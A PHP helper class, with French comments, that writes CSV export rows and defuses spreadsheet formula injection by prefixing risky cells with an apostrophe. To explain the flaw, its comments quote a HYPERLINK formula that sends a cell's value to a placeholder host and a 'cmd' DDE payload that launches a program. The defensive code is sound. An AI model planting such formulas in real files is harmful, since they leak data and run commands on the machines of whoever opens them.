<?php

declare(strict_types=1);

namespace App\Support;

/**
 * UNE ecriture de ligne CSV pour tous les exports du portail.
 *
 * ══ LE DEFAUT ════════════════════════════════════════════════════════════
 *
 * Un tableur qui ouvre un CSV EXECUTE toute cellule commencant par `=`, `+`,
 * `-` ou `@` comme une formule — et une tabulation ou un retour chariot en
 * tete peuvent masquer ce premier caractere. Or les exports recopient des
 * valeurs que le portail ne choisit pas : le nom d'un compte (controle sur sa
 * seule longueur, a la creation comme a l'import), le paquet, la version et le
 * resume d'une vulnerabilite (rapportes par la MACHINE scannee). Un compte nomme
 * `=HYPERLINK("https://exemple.invalid/?"&A1;"Ouvrir")` devenait un lien
 * piege dans le journal d'audit de l'administrateur qui l'exporte.
 *
 * ══ LA PARADE ════════════════════════════════════════════════════════════
 *
 * Celle de l'OWASP (« CSV Injection ») : prefixer d'une apostrophe toute
 * cellule qui commence par l'un de ces six caracteres. Le tableur la lit alors
 * comme du TEXTE. Le contenu n'est pas retire, seulement desarme.
 *
 * Les guillemets et separateurs, eux, sont deja echappes par `fputcsv()` : ce
 * n'est pas la meme famille de defaut, et elle n'a pas besoin d'aide.
 *
 * ══ CE QUI N'EST PAS PREFIXE, ET POURQUOI ════════════════════════════════
 *
 * Un `int` ou un `float` PHP. Un nombre est numerique PAR CONSTRUCTION : il ne
 * peut porter ni lettre ni operateur, donc aucune formule, et un compteur ou un
 * age de cle negatif doit rester un nombre que le tableur sait additionner. Une
 * CHAINE qui ressemble a un nombre negatif (`"-5"`), elle, est prefixee : le
 * type ne garantit rien de son contenu, et rien ne distingue `"-5"` de
 * `"-5+cmd|' /C calc'!A0"` sans relire la cellule comme le ferait le tableur.
 *
 * ══ POURQUOI UNE SEULE FONCTION ══════════════════════════════════════════
 *
 * Trois exports, et chacun avait sa propre fermeture autour de `fputcsv()`. Une
 * regle recopiee trois fois finit par n'etre tenue que deux : le test
 * `ExportsCsvNeutralisesTest` exige donc que ce fichier soit le SEUL appelant de
 * `fputcsv()` sous `app/`.
 */
final class Csv
{
    /** Les premiers caracteres qu'un tableur lit comme le debut d'une formule. */
    private const DECLENCHEURS = ['=', '+', '-', '@', "\t", "\r"];

    /**
     * Ecrit UNE ligne, chaque cellule neutralisee.
     *
     * `$escape` est passe EXPLICITEMENT, a sa valeur historique : PHP 8.4
     * deprecie l'ABSENCE de l'argument, pas sa valeur. Le passer tait
     * l'avertissement sans changer un octet de la sortie (voir E-24).
     *
     * @param  resource  $flux
     * @param  array<int, mixed>  $cellules
     */
    public static function ligne($flux, array $cellules): void
    {
        fputcsv($flux, array_map(self::cellule(...), $cellules), ',', '"', '\\');
    }

    /** La cellule telle qu'un tableur la lira comme du texte, jamais comme une formule. */
    public static function cellule(mixed $valeur): mixed
    {
        if ($valeur === null || is_int($valeur) || is_float($valeur) || is_bool($valeur)) {
            return $valeur;
        }

        $texte = (string) $valeur;

        return $texte !== '' && in_array($texte[0], self::DECLENCHEURS, true)
            ? "'" . $texte
            : $texte;
    }
}
